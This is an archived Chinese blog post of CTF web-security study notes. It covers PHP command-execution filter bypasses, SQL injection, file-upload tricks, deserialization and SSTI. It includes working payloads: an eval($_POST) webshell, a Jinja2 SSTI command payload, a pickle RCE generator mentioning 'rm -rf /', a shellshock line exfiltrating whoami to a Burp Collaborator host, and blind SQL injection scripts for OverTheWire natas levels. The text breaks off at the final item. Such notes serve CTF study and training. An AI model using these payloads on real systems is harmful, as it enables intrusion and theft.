---
title: CTF 知识点整理
author: guayu-kakeru
blog_name: guayu-kakeru
blog_url: https://guayu-kakeru.github.io/
source_url: https://guayu-kakeru.github.io/posts/82714.html
published_at: '2026-10-06'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- 笔记
- 知识点
summary: CTF 知识点整理
license: 版权归原作者所有
content_hash: sha256:09e9c4413af241054f90a7119fa99b1d0fcb3c95a763fdfe555e6c8e086c3045
---

> **原文标题**：CTF 知识点整理
> **作者 / 博客**：guayu-kakeru（[guayu-kakeru](https://guayu-kakeru.github.io/)）
> **原文链接**：<https://guayu-kakeru.github.io/posts/82714.html>
> **发布日期**：2026-10-06 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## WEB

### RCE

一些常见的php无参数函数

```php
   end() - 读取数组最后一个元素
   localeconv() – 函数返回一个包含本地数字及货币格式信息的数组 第一个是.
   pos() – 返回数组中的当前单元, 默认取第一个值
   next – 将内部指针指向数组下一个元素并输出
   scandir() – 扫描目录
   array_reverse() – 翻转数组
   array_flip() - 键名与数组值对调
   readfile()
   array_rand() - 随机读取键名
   var_dump() - 输出数组，可以用print_r替代
   file_get_contents() - 读取文件内容，show_source,highlight_file echo 可代替
   get_defined_vars() -  返回由所有已定义变量所组成的数组
   current() - 读取数组的第一个元素
phpinfo() -显示php详细内容
```

## 1. 利用webshell或者` ` php会执行里面的语句，相当于shell_exec

![image-20241212120010066](./images/01.webp)

在一些题目中可能会ban掉非常多的函数

但是php中可以使用==` `== 反引号来执行命令，比如print_r(`dir+\`) 打印出目录（和ls一个效果 ==nl== 相当于cat

还有一个通用的办法，是利用webshell。 比如在这道题中的限制都是针对code的，然后会运行eval($code) , 那我们完全可以利用code重新写一个php文件，这样网站会创建我们写的文件，文件中的内容是

![image-20241212130025192](./images/02.webp)

这样子就可以绕过code，直接执行post中传入的参数1的内容。

但是关键的一点，要现在bp将两个内容encode成url，在hackbar中要在encode一次

（猜测是因为只encode一次会变成php文件 在encode会变成扩展名为php的文本类型

在用hackbar执行 命令之后，就可以访问到这个shell.php， 再利用bp，将参数1赋值成你想要的东西 利用 shell_exec()函数 如1 = shell_exec(‘ls’);

### 2 正则匹配没有那么严格 利用取反和url编码成不可见字符

![image-20241213194056700](./images/03.webp)

这里的黑名单是针对特定的字符，我们可以把指令通过==取反==和url编码成不可见的字符从而逃过匹配。 所以这里是一个==取反再取反== 的过程，就是先把需要的字符取反，然后再传入参数的时候再取反

但是取反之后payload必须按照(函数名)（） 的格式传入，不然取反之后php不知道哪一块是函数。

![image-20241213194723267](./images/04.webp)

==～==是php中的取反操作

![image-20241213194807722](./images/05.webp)

所以payload为

```c++
?wllm=(~8C%86%8C%8B%9A%92)(~%93%8C%DF%D0);
```

同样的道理，再编写cat 和/f*的payload

这有一篇csdn总结无字幕数字绕过正则表达式总结的<https://blog.csdn.net/miuzzx/article/details/109143413>

### 几个外部执行命令的区别

```mel
shell_exec()
通过 shell 环境执行命令，并且将完整的输出以字符串的方式返回。
也就是说，PHP 先运行一个 shell 环境，然后让 shell 进程运行你的命令，并且把所有输出已字符串形式返回，如果程序执行有错误或者程序没有任何输出，则返回 null.

exec()
string exec ( string $command [, array &$output [, int &$return_var ]] )
与 shell_exec () 不一样，exec 不会创建 shell 进程，可以理解是 php 进程直接创建一个子进程，运行指定的命令，返回值只返回命令的最后一行，所有的返回已参数形式返回，上面的 $output, 进程的退出代码以另外一个参数变量返回，上面的 $return_var

passthru()
void passthru ( string $command [, int &$return_var ] )
与 exec () 类似，唯一不同的是，命令的所有输出返回内容都不再导入到 PHP 环境，而是直接作为输出内容，返回到浏览器的输出上，等效是把所有返回内容直接 echo 输出.

system()
这个方法和 passthru () 类似，但是 system () 方法会在程序的每行输出的时候执行一次缓存输出动作，可以理解为，只要外部程序输出一行，php 就会马上把内容推送到浏览器，无论这个内容是否足够大. php 通常为了输出效率，都会有一个输出缓存，会等到输出内容足够大之后，再一次输出返回. system () 方法则强制输出内容立刻推送，即使输出的内容只有一个字母。如果客户端具有实时打印服务器的返回 http 内容流的能力，就可以看到 system () 的实时推送效果.
```

---

1. 在修改请求头的时候考虑加上X-Forwarded-For: 127.0.0.1
   X-Forwarded-For（XFF）是一个HTTP请求头字段，通常用于标识客户端的真实IP地址，即使请求经过了多个代理或负载均衡服务器。
   在流量包（网络抓包）中，**Referer**（有时写作 `Refer`）是 HTTP 请求头字段之一，主要用于指示当前请求是从哪个页面跳转过来的。它的作用是告诉服务器，用户是从哪个 URL 访问当前资源的。
2. 得到信息没有flag字样的时候想想是不是base64等编码
3. php伪协议无法使用就用日志注入 蚁剑中的https证书忽略打开 做过一题限制了显示个数 所以不能尝试太多
4. md5相同但是字符串不同：
5. md5(‘240610708’) = 0e462097431906509019562988736854
   md5(‘QNKCDZO’) = 0e830400451993494058024219903391
    md5(‘aabg7XSs’) = 0e087386482136013740957780965295
    md5(‘aabC9RqS’) = 0e260421314791580664869894734725
    314282422 QLTHNDT EEIZDOI```
6. 双md5 都是0e开头：
   CbDLytmyGm2xQyaLNhWn

770hQgrBOjrcqftrlaZk

7r4lGXCH2Ksu2JNT3BYM
6. sql注入单引号被过滤的时候用双引号
7. 常见sql注入过滤

- **空格过滤** → 用 `/**/`、`%0a`、`%0d` 代替。
- **引号过滤** → 用 `Hex` 编码或字符串函数（如 `CHAR(97)`）。
- **关键词过滤** → 尝试大小写、内联注释（`SEL/*!*/ECT`）、冗余语法（`UNION ALL SELECT`）。
- **逗号过滤** → 使用 `JOIN` 代替 `UNION SELECT 1,2,3`。
- **等号过滤** → 用 `LIKE` 或 `IN` 绕过，例如 `WHERE id LIKE 1`。

7. 数据库查询长度超出待查询的字符串后会返回特殊字符 NULL 或者 ！等
8. md5($str, false) 这是md5的默认情况 返回32位16进制数 如果是 md5($str, true)就返回16位二进制数 ffifdyop 是true参数时候的漏洞 md5 (‘ffifdyop’,true)=’or’6xxxxxx
9. php函数`glob('*');`查看当前目录中的文件 配合 `highlight_file('$filename')`查看
10. php中`<?php`等价于`<?=` 可以减少字符数
11. 在 php 中 “.user.ini” 有如下解释：php 会在每个目录下搜寻文件名，如果设定为空字符串则 php 不会搜寻，也就是在 “.user.ini” 中如果设置了文件名，那么任意一个页面都将该文件中的内容包含进去。有两种方法：
    auto_prepend_file: 在页面顶部加载文件
    auto_append_file: 在页面底部加载文件
12. 在 php 中，使用 `Content-Type: multipart/form-data;` 上传文件时，会将它保存在临时文件中，在 php 的配置中 `upload_tmp_dir` 参数为保存临时文件的路经，linux 下面默认为 `/tmp`。也就是说只要 php 接收上传请求，就会生成一个临时文件。如果具有上传功能，那么会将这个文件拷走储存。无论如何在执行结束后这个文件会被删除。并且 php 每次创建的临时文件名都有固定的格式，为 phpXXXX.tmp（Windows 中）、php**.tmp（Linux 中）。我们可以发送一个上传文件的 post 包，此时 php 会将我们上传的文件保存在临时文件夹下，默认的文件名是 /tmp/phpxxxxxx，文件名最后 6 个字符是随机的大小写字母。如 /tmp/php123abc
13. mysql中的反引号是为了区分 MYSQL 的保留字与普通字符，所以没有过滤反引号就可以用反引号来绕过
14. mysql可以用load_file()函数读取文件union select load_file(‘path_to_file’) 目录可以选/var/www/html/
15. 在 MySQL 中，`WHERE` 子句在比较字符串时会忽略字符串末尾的空格。例如，当执行 `SELECT * FROM table WHERE column = 'cs ';` 时，MySQL 会将其视为 `'cs'` 进行比较，只要 `column` 列的值为 `'cs'` 就会匹配成功。这一特性可以用于绕过一些输入过滤机制。
16. - **CHAR 和 VARCHAR 列有最大长度限制**：当给 `CHAR` 或 `VARCHAR` 列赋值时，如果值的长度超过了列的最大长度，就会对值进行裁剪以使其适合列的长度。
      所以比如可以创建一个用户，知道有admin 但是可以再创建，可以输入admin然后很多空格加一个字符 这样子还是可以创建admin 然后密码是空的

- **严格 SQL 模式的影响**：

  - **严格模式下**：如果被裁掉的字符不是空格，会产生错误并禁用值的插入。
  - **非严格模式下**：不管被裁掉的字符是什么，都会直接截断值，不会产生错误。

17. nl 命令在 [linux](http://codex.wordpress.org.cn/Linux) 系统中用来计算文件中行号。nl 可以将输出的文件内容自动的加上行号！其默认的结果与 cat -n 有点不太一样， nl 可以将行号做比较多的显示设计，包括位数与是否自动补齐 0 等等的功能。（一般对输入字符有限制的时候用
18. 在大多数 Linux 系统中，PHP 默认会将 Session 数据存储在 `/tmp` 目录下，文件名通常以 `sess_` 为前缀，后跟 Session ID。

    ```awk
    /tmp/sess_abc123def456
    ```
19. 写入的 session 马上又会被删除，使用我们利用 bp 不断的发包
20. 在单引号字符串中插入单引号的办法`'"'"'`
    原理： **将字符串拆分成多段**，通过交替使用单引号 `'` 和双引号 `"`，间接插入单引号字符。

    ```autoit
    # 错误示例，会导致解析错误 echo 'This is a 'test' string.'
    # 正确示例 echo 'This is a '"'"'test'"'"' string.'
    #等效于
    '<?php system (' + "'" + 'cat fl*' + "'" + ');?>'
    ```
21. `forward_static_call_array()` 是 PHP 中的一个内置函数，它允许在运行时动态地调用一个静态方法。其作用类似于 `call_user_func_array()`，但专门用于静态方法调用。

```smali
forward_static_call_array(['类名', '静态方法名'], 参数数组);
forward_static_call_array( callable $function , array $parameters )
```

与 `call_user_func_array()` 的区别:`call_user_func_array()` 也可以用于调用静态方法：但 `forward_static_call_array()` 主要用于静态上下文，特别是在继承场景下，确保调用的是当前类或子类的方法，而不是基类的方法。
在 PHP 中，默认命名空间为 `/`，因此调用静态方法时可以使用**绝对路径**：
23. 在 php 当中默认命名空间是 \，所有原生函数和类都在这个命名空间中。普通调用一个函数，如果直接写函数名 function_name () 调用，调用的时候其实相当于写了一个相对路径；而如果写 \function_name () 这样调用函数，则其实是写了一个绝对路径。如果你在其他 namespace 里调用系统类，就必须写绝对路径这种写法。
24.浏览器内部使用 32 位带符号的整数，来储存推迟执行的时间。这意味着 setTimeout 最多只能推迟执行 2147483647 毫秒（24.8 天）超过这个时间会发生溢出。
25. php伪协议

```stata
1）file:// 访问本地文件系统
2）http:// 访问 HTTP (S) 网址
3）ftp:// 访问 FTP (S) URL
4) php:// 访问各个输出输入流
5) zlib:// 处理压缩流
6) data:// 读取数据
7) glob:// 查找匹配的文件路径模式
8) phar:// PHP 归档
9) rar:// RAR 数据压缩
```

 用data伪协议PHP 中直接将数据当作文件流进行读取data://text/plain;base64,[base64] 就是用这个直接写入一个php代码块
26. `$IFS`（Internal Field Separator）是 Bash 里的内部字段分隔符，默认是空格。[cisp-pte课程笔记](../cisp-pte/cisp-pte%E8%AF%BE%E7%A8%8B%E7%AC%94%E8%AE%B0.md##%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1) ^e8adb4
27. php3，php5，pht，phtml，phps 都是 php 可运行的文件扩展名
28. php 的特性，当序列化后对象的参数列表中成员个数和实际个数不符合时会绕过 __weakup ();PHP5 < 5.6.25、PHP7 < 7.0.10
29. 如果 PHP 代码使用了 `__autoload()` 或 `spl_autoload_register()`，那么在 `unserialize()` 时，PHP 会尝试自动加载不存在的类。攻击者可能通过控制 `autoload` 机制，使其加载恶意代码。

```perl
   spl_autoload_register(function($class) {
    include "/tmp/$class.php"; // 如果 class 不存在，会自动尝试加载
});

unserialize('O:8:"Malicious":0:{}');
```

30. `file_get_contents()` 是 PHP 读取文件内容的函数，它可以：

- 读取本地文件 (`file://`)
- 读取远程文件 (`http://` / `https://`)
- 读取特殊流 (`php://input`, `data://` 等)
- 读取压缩文件 (`compress.zlib://`)

31. `data://` 伪协议允许在 URL 直接存储数据，而不需要实际文件。

    ```livecodeserver
    http://127.0.0.1/include.php?file=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2b
    http://node7.anna.nssctf.cn:22738//test2222222222222.php?a=data://text/plain,I%20want%20flag
    ```
32. `php://input` 执行 POST 数据中的 php 代码 `enctype="multipart/form-data"` 的时候 `php://input` 是无效的
33. url在字符前加`~`就是取反，可以用于字母绕过

    ```php
       <?php

    	echo var_dump(urlencode(~'system'));
    ?>
    ```
34. .htaccess 是一个纯文本文件，它里面存放着 Apache 服务器配置相关的指令。

    .htaccess 主要的作用有：URL 重写、自定义错误页面、MIME 类型配置以及访问权限控制等。主要体现在伪静态的应用、图片防盗链、自定义 404 错误页面、阻止 / 允许特定 IP/IP 段、目录浏览与主页、禁止访问指定文件类型、文件密码保护等。

    .htaccess 的用途范围主要针对当前目录。

    ```apache
    <FilesMatch "\.jpg$">
    SetHandler application/x-httpd-php
    </FilesMatch>
    ```
35. `extractvalue (1,concat (0x7e,database ()))`

EXTRACTVALUE() 是 MySQL 的一个 XML 处理函数，它用于从 XML 数据中提取特定的值.但如果传入 非 XML 结构 的 XPath，会报错，并在错误信息中泄露数据.CONCAT() 用于拼接字符串。0x7e 是 十六进制的 ~（波浪号）用于报错信息可以回显
36. sql注入中可以用substring函数来绕过字符长度限制
37. 在linux中命令中间有分隔符，单引号双引号反斜杠反引号也可以照样执行命令比如``` l''s l""s l\s l``s ```
38. `#`的url编码是%23 `'`的是%27 `\n`是%0a
39. 在 PHP 中，如果 `md5()` 作用于一个**数组**，它不会计算哈希，而是返回 `NULL`，但**不会报错**（因为 `error_reporting(0);` 关闭了错误输出）。
 所以可以用数组来绕过md5验证
40. 在 PHP 中，`!==` 和 `!=` 都是 **比较运算符**，但它们有不同的比较方式： ^e8473e

| 运算符 | 作用 |
| --- | --- |
| `!=` | **不等于**（只比较值，允许类型转换） |
| `!==` | **全不等**（值或类型不同都算不等） |
| 41. 在 PHP 中，`$_REQUEST` 是一个超全局变量，用于获取通过多种方式（如 `GET`、`POST`、`COOKIE`）发送到脚本的数据。 |  |
| 42. php序列化中的表示`O:<类名长度>:"<类名>":<成员数量>:{<成员>}` |  |
| 43. php中的`$str = preg_replace('/NSSCTF/',"",$_GET['str']);`如果是将敏感词置换为空，就可以用双写置换，这里就是`NSSNSSCTFCTF` |  |
| 44. 只能写三个字符但是比一个很大的数字大可以用科学计数法9e9 |  |
| 45. intval() 是 PHP 的一个函数，它用于将变量转换为整数（integer）。它的基本用法如下： |  |

```php
intval(mixed $value, int $base = 10): int
```

$value（必需）：要转换的值，可以是字符串、浮点数、布尔值等。

$base（可选）：进制，默认为 10。仅当 $value 是字符串时有效，可用于转换不同进制的数字（如二进制、十六进制）。

```scss
echo intval("42"); // 输出: 42
echo intval("42abc"); // 输出: 42（遇到非数字字符停止转换）
echo intval("abc42"); // 输出: 0（无法转换则返回 0）
echo intval(4.9); // 输出: 4（直接取整，不是四舍五入）
echo intval(-4.9); // 输出: -4
```

46. `%09`的url解码是/t（制表符）有时候空格绕过${IFS}也不行的时候用这个
47. 在文件内容的开头输入 `GIF89a` 主要用于绕过 **MIME 类型检测** 和 **Web 服务器的文件格式验证**，在有检测上传文件类型的题目中可以在修改成jpg文件的前面加上这句
48. 文件上传的题目如果对文件的类型有检测就要修改MIME就是content-type 比如image/jpeg
49. 一些题目中如果过滤了?或者php。又要上传一句话木马，可以上传script版本的

```xml
<script language="php">@eval($_POST['a']);</script>
```

50. PHP 中的 `call_user_func()`函数：

call_user_func() 是 PHP 的一个回调函数调用方法，它可以用于 动态调用函数 或 类的方法，即在运行时决定要执行哪个函数，而不是在代码编写时就固定。

```perl
class Demo {

	static function sayHello($name) {

		return "Hello, $name!";

	}

}
echo call_user_func(["Demo", "sayHello"], "Alice");
```

51. 都是两个数字一组的加密字符串，不一定是hex，还有可能是tapcode敲击码
52. sql注入中，如果or或者union这种关键字被过滤尝试双写绕过,而且比如or被过滤那information里面含or也会被过滤
53. sql中 `LIMIT` 主要用于 **限制查询结果的数量**，通常用于分页、提高查询效率等。
    `SELECT * FROM table_name LIMIT 偏移量，数量;`，就是在你确定sql语句没错的时候，返回的内容没错但是不是想要的，可以在后面加上limit 1,1试试
54. sql注入中最后知道列名查值的时候，1，group_concat(),3这里括号中的名字不要引号，最后的from也不用。在爆表的时候要在库名和列名要在后面的库名或者表名加引号
55. 蚁剑成功连接之后如果无法看到里面的文件，试试虚拟终端中查看
56. 如果是文件上传题对图片的宽和高有要求，尝试在木马文件上面自己定义宽和高

    ```cpp
    #define height 1
    #define width 1
    ```
57. die函数也能调用__toString()方法
58. **__wakeup () 绕过漏洞存在的版本需要满足  PHP5 < 5.6.25     PHP7 < 7.0.10**
59. 如果cat无法查看，尝试tac
60. `$md5[0]==md5($md5[0])` 绕过可以使用 0e215962017，因为这个值的md5也是0e开头的
61. 在 Python 正则表达式中，”.” 表示匹配除了换行符之外的任意单个字符，”*“ 表示匹配前面的字符零次或多次。因此，”.*“ 表示匹配任意长度的字符序列，这也被称为贪婪匹配 (greedy matching)。 注意到这个除了换行符以外，所以可以用%a绕过一些正则匹配，前面是换行就匹配不到
62. linux中`*`会把目录中的第一个匹配到的文件名当作命令 剩下的文件名当作参数执行
63. Apache 解析漏洞主要是因为 Apache 默认一个文件可以有多个用。分割得后缀，当最右边的后缀无法识别（mime.types 文件中的为合法后缀）则继续向左看，直到碰到合法后缀才进行解析（以最后一个合法后缀为准） 在一些文件上传问题中可能出现这个问题 所以如果黑名单比较简单，后缀名只看从第一个.开始，就可以上传类似1.php.aaa这样的文件
64. apache 换行解析漏洞

    影响范围：2.4.0-2.4.29 版本

原因：合法后缀配置文件中的正则表达式中 $ 不仅匹配字符串结尾位置，还可以匹配 \n 或 \r，在解析 php 时，1.php\x0A 将按照.php 进行解析，而’.php\x0A’ != ‘.php’, 可能过滤时过滤了.php 但没有过滤.php\x0A 从而实现绕过。配置文件：过滤后缀名.phpapache 2.4.7 无法上传 hhh.php, 上传 hhh.php.xxx 可以绕过。
65. 两个变量同时指向同一个内存地址也可以绕过wakeup,因为这样就是修改另一个变量从而修改被修改的变量的值
66. mt_srand (seed) 用于 初始化随机数生成器，其中 seed 是随机数种子。影响：如果使用相同的 seed，那么后续调用 mt_rand () 生成的随机数 始终相同。
67. 参数传递是大括号的时候，考虑原型链污染，使用的是`__proto__`这个私有属性
68. 当你试图访问一个**不存在**或**不可访问**（如 `private`）的属性时，`__get()` 方法会被自动调用。
 在 PHP 中，`__call()` 是一个 **魔法方法**，当调用**未定义**或**不可访问**（如 `private`）的方法时，它会被自动触发。
68. python中：

- `__class__` 获取对象的类。
- `__init__` 获取类的构造方法。
- `__globals__` 获取该类**定义时的全局变量**。

69. http请求头中的character就是cookie中设置 `Cookie: character=admin`
70. 只允许上传某个特定后缀名的时候，尝试在bp中修改，在限制的文件类型后面再加php
71. .htaccess

    ```maxima
    #define width 1; #define height 1; AddType application/x-httpd-php .jpg php_value auto_append_file "php://filter/convert.base64-decode/resource=shella.jpg" ErrorDocument 404 %{file:/flag} 解释这个是个什么代码
    ```
72. 原始抓包中的数据如果是URL编码，则发送payload也要url编码
73. sql报错注入还有updatexml函数

    ```apache
    UPDATEXML(xml_data, xpath_expression, new_value)

    #示例
    time=updatexml (1,substring (concat (0x7e,(select group_concat (schema_name) from information_schema.schemata),0x7e),25,50),3)
    ```
74. python过滤了一些关键字，可以运行exec的时候，试试base64 exec ‘base64’.decode(‘decode’)
75. ssrf重定向漏洞用到的是refer
76. shellshock漏洞:，Bash **在解析环境变量时存在漏洞**，如果环境变量的值以 `()` 开头并带有 **额外的命令**，Bash 会**在解析时执行这些命令**，即使它们不在函数体内。

    ```arcade
    (){ :; }; /usr/bin/nslookup $(whoami).BURP-COLLABORATOR-SUBDOMAIN
    ```
77. sql注入的时候，如果查询被截断，就考虑是字符限制，把原始查询的字符删掉
78. 如果在发包的时候，输入封号会造成消息的截断，可以用url编码%3B替代
79. `__invoke()` 是一个魔术方法（Magic Method），用于使对象像函数一样被调用。它的作用是让一个对象能够像普通函数一样执行，而不需要显式调用方法。当**试图把一个对象当作函数调用**时，就会自动触发 `__invoke()` 方法。

    ```haxe
    $obj = new CallableClass(); $obj("这是 __invoke 被触发的示例"); // 触发 __invoke()
    ```
80. 要把一个对象赋值给一个对象属性，而且还是私有的属性，我们不能直接赋值，也不能在外面赋值，但是我们可以使用 `__construct` 构造函数来赋值。
81. private 属性的内容会有不可见字符，所以有时候要用urlencode序列化之后的内容
82. flask的pin码泄漏可以去 /console /debugger界面执行任意命令，但是执行命令不能用os.system 只会返回0 要用os.popen().read()
83. preg_match /i是大小写不敏感的
84. 双后缀绕过文件上传限制的时候，gif可以在文件头写GIF89a然后插入php代码，gif这个后缀名有时候会执行php文件

    ```php
       GIF89a
    <?php
    // php reverse shell
    ?>
    ```
85. php中的__set函数当试图为一个未定义或不可访问（如私有或受保护）的属性赋值时 调用 get也是

```erlang
- **`__get($name)`**：当尝试读取对象中未定义或不可访问的属性时，自动调用此方法。

- **`__set($name, $value)`**：当尝试为对象中未定义或不可访问的属性赋值时，自动调用此方法。
```

示例

```php
  <?php
class Example {
    private $data = [];

    public function __get($name) {
        echo "获取属性 '$name'\n";
        return $this->data[$name] ?? null;
    }

    public function __set($name, $value) {
        echo "设置属性 '$name' 为 '$value'\n";
        $this->data[$name] = $value;
    }
}

$example = new Example();
$example->property = 'value'; // 调用 __set()
echo $example->property;      // 调用 __get()
?>
设置属性 'property' 为 'value'
获取属性 'property'
value
```

86. php中的几类属性： public公有的属性或方法可以在任何地方被访问，包括类的内部、外部以及子类中
 private私有的属性或方法只能在其定义的类内部被访问，不能在子类或类的外部访问
 protected受保护的属性或方法只能在类的内部、子类或父类中被访问，不能在类的外部直接访
87. **`__debugInfo()`**：使用 `var_dump()` 打印对象时自动调用。**`__sleep()`**：使用 `serialize()` 函数序列化对象时自动调用。
88. jinja2ssti注入payload

```twig
{% for c in [].__class__.__base__.__subclasses__() %} {% if c.__name__=='_IterationGuard' %} {{ c.__init__.__globals__['__builtins__']['eval'](web随记/"__import__('os').popen('whoami').read()") }} {% endif %} {% endfor %}
```

89. python 中的pickle反序列化漏洞： pickle.loads()是不安全的！ 它可以执行任意 Python 代码，如果攻击者构造恶意的 pickle 数据，就能远程执行命令(RCE)
 **利用方式** ：攻击者可以构造一个恶意 `pickle` 对象，其中包含一个 `os.system("command")`，然后将其 Base64 编码并提交到 `/import` 端点。

```python
   import pickle
   import base64
import os
class Exploit:
    def __reduce__(self):
        return (os.system, ("touch /tmp/hacked",))  # 或者 "rm -rf /"

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(payload)  # 生成恶意 Base64 字符串
```

 opcode版本

```python
import pickle,pickletools
import base64
opcode = b'''cos
system
(S'mkdir static && set > ./static/1'
tR.
'''
pickletools.dis(opcode)
print(base64.b64encode(opcode).decode())
```

90. flask框架题里面，可以访问任意的url的时候 在`/proc/self/cmdline` 可以读取当前进程的命令，所以可以得到所在的路由
91. linux中的mac地址在`/sys/class/net/eth0/address` 如果用mac地址作为随机种子，要去掉冒号，然后加上0x变成十六进制，因为随机种子一般是1位
92. 注意题目python执行的版本不同，有的题目用python2执行的，比如随机种子生成中两个版本的python生成的结果就不一样
93. 在一些无回显的题目中，如果要把返回内容写会到文件，注意flask框架的根目录很可能是/app 写到静态文件`/app/static/xxx`中
94. 在 Flask 中，`url_for` 是一个用于生成 URL 的函数，而 `current_app` 是一个指向当前 Flask 应用实例的全局代理对象。当在 Jinja2 模板中使用 `url_for` 时，可以通过访问其 `__globals__` 属性来获取当前应用实例，即 `current_app`，进而访问其 `config` 属性。
 `{{url_for.__globals__['current_app'].config}}`
95. 根据回显的sql脚本 二分法优化

```python
# -*- coding: utf-8 -*-
import requests
auth = ("natas15", "SdqIqBsFcz3yotlNYErZSZwblkm0lrvx")
url = "http://natas15.natas.labs.overthewire.org/index.php"

password = ""
password_length = 32  # 题目默认32位
for i in range(1, password_length + 1):
    low,high = 32,126

    while low < high:
        mid = (low + high) // 2
        payload = f'natas16" and ascii(substr(password,{i},1)) > {mid} -- -'
        r = requests.get(url, auth=auth, params={"username": payload})

        if "user exists" in r.text:
            low = mid + 1
        else:
            high = mid
    if low == high:
        password += chr(low)
        print(f"Found {i}-th character: {password}")
print(f"Final Password: {password}")
```

96. sql注入里面用时间盲注的requests的返回时间函数是r.elapsed.total_seconds()
97. mysql中的like是大小不敏感的 如果要大小写敏感就要用 like binary
98. mysql中if函数的最后一个参数的值是条件不成立的时候返回的值 比如`if(password like binary "%{i}%",sleep({time}),1)` 成立执行第二个参数，不成立执行第三个参数
99. 时间盲注脚本，可以先确定有什么字符优化一下

```routeros
import requests

import string
a = ''

url = 'http://natas17.natas.labs.overthewire.org/index.php'
auth = ("natas17", "EqjHJbo7LFNb8vwhHb9s75hokh5TF0OC")
time = 5

c = string.ascii_letters + string.digits

sure = ''

for i in c:

    username = f'natas18" and if(password like binary "%{i}%",sleep({time}),1) -- -'

    r = requests.get(url=url, auth=auth, params={"username": username})

    if r.elapsed.total_seconds() >= time:
        sure += i
        print(f"[+]password certain: {i}")

for i in range(1,33):
    for x in sure:
        username = 'natas18" and ascii(substr(passwd,{i},1)) = ascii("{x}") and sleep({t}) -- -'.format(i=i,x=x,t=time)
        r = requests.get(url=url,auth=auth,params={"username":username})

        if(r.elapsed.total_seconds() > time):
            a +=x
            print (a)
            break

print(f"Final Password: {a}")
```

100. hex分为普通的hex和asciihex 字符串的时候用asciihex
101. 在 PHP 中，`strstr()` 函数用于在一个字符串中查找指定的子字符串，并返回从该子字符串首次出现的位置开始的剩余部分。
102. POST请求的通用头
     #### **通用头**

- **`Content-Type`**
   指定请求体的数据格式，常见值：

  - `application/x-www-form-urlencoded`（表单数据，默认格式）
  - `multipart/form-data`（文件上传或复杂表单）
  - `application/json`（JSON 数据）
  - `text/xml`（XML 数据）

103. 在 PHP 里，若向 `strcmp` 函数传入数组而非字符串，会引发警告并返回 `null`。由于 `null` 在布尔上下文中被视为 `false`，经过逻辑非运算符 `!` 处理后就变成了 `true`。因此，当你以数组形式传入 `passwd` 参数时，这个条件表达式会被判定为真，从而实现绕过。 `passwd[]=1`
104. 要看文件b的内容，但是只能在文件b写内容和在文件b里面 ，可以写`<?php include '/etc/natas_webpass/natas26'; ?>`
105. 如果在请求头中用base64的编码要把=和/ url编码
106. php中读取文件目录的函数还有scandir 过滤了. 可以用chr(47) 也就是chr + ascii码的方式绕过
107. php中的show_source是查看内容的函数 或者file_get_contents
108. nginx配置文件在`/usr/local/nginx/conf/nginx.conf`
109. `find / -name '*' -exec grep -H 'NSS' {} \; 2>/dev/null` 藏flag的时候这么找所有的
110. sql注入中substr被过滤 输出字符又被限制的时候用mid示例`mid(group_concat(flag),20,20)` 第二个参数表示从第几个开始，最后一个参数表示提取多少
111. mysql中的substr索引从1开始不是0
112. sql报错注入的extractvalue和updatexml函数只能返回32个字符 right(),left()，substr()来截取字符串
113. php md5强比较=== payload

```llvm
a=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2
b=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%02%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%d5%5d%83%60%fb%5f%07%fe%a2
```

114. sha1强比较 payload

```llvm
array1=%25PDF-1.3%0A%25%E2%E3%CF%D3%0A%0A%0A1%200%20obj%0A%3C%3C/Width%202%200%20R/Height%203%200%20R/Type%204%200%20R/Subtype%205%200%20R/Filter%206%200%20R/ColorSpace%207%200%20R/Length%208%200%20R/BitsPerComponent%208%3E%3E%0Astream%0A%FF%D8%FF%FE%00%24SHA-1%20is%20dead%21%21%21%21%21%85/%EC%09%239u%9C9%B1%A1%C6%3CL%97%E1%FF%FE%01%7FF%DC%93%A6%B6%7E%01%3B%02%9A%AA%1D%B2V%0BE%CAg%D6%88%C7%F8K%8CLy%1F%E0%2B%3D%F6%14%F8m%B1i%09%01%C5kE%C1S%0A%FE%DF%B7%608%E9rr/%E7%ADr%8F%0EI%04%E0F%C20W%0F%E9%D4%13%98%AB%E1.%F5%BC%94%2B%E35B%A4%80-%98%B5%D7%0F%2A3.%C3%7F%AC5%14%E7M%DC%0F%2C%C1%A8t%CD%0Cx0Z%21Vda0%97%89%60k%D0%BF%3F%98%CD%A8%04F%29%A1&array2=%25PDF-1.3%0A%25%E2%E3%CF%D3%0A%0A%0A1%200%20obj%0A%3C%3C/Width%202%200%20R/Height%203%200%20R/Type%204%200%20R/Subtype%205%200%20R/Filter%206%200%20R/ColorSpace%207%200%20R/Length%208%200%20R/BitsPerComponent%208%3E%3E%0Astream%0A%FF%D8%FF%FE%00%24SHA-1%20is%20dead%21%21%21%21%21%85/%EC%09%239u%9C9%B1%A1%C6%3CL%97%E1%FF%FE%01sF%DC%91f%B6%7E%11%8F%02%9A%B6%21%B2V%0F%F9%CAg%CC%A8%C7%F8%5B%A8Ly%03%0C%2B%3D%E2%18%F8m%B3%A9%09%01%D5%DFE%C1O%26%FE%DF%B3%DC8%E9j%C2/%E7%BDr%8F%0EE%BC%E0F%D2%3CW%0F%EB%14%13%98%BBU.%F5%A0%A8%2B%E31%FE%A4%807%B8%B5%D7%1F%0E3.%DF%93%AC5%00%EBM%DC%0D%EC%C1%A8dy%0Cx%2Cv%21V%60%DD0%97%91%D0k%D0%AF%3F%98%CD%A4%BCF%29%B1
```

115. php中用get和post传入的参数如果有.和空格会转换成下划线_,如果是+号会转换成空格
116. 把字母数字全部禁用，后面是执行两个变量的动态函数，可以通过\create_function调用全局函数，并且绕过waf，然后b用}闭合插入想要执行的命令，最后`/*`注释后面的内容

```ruby
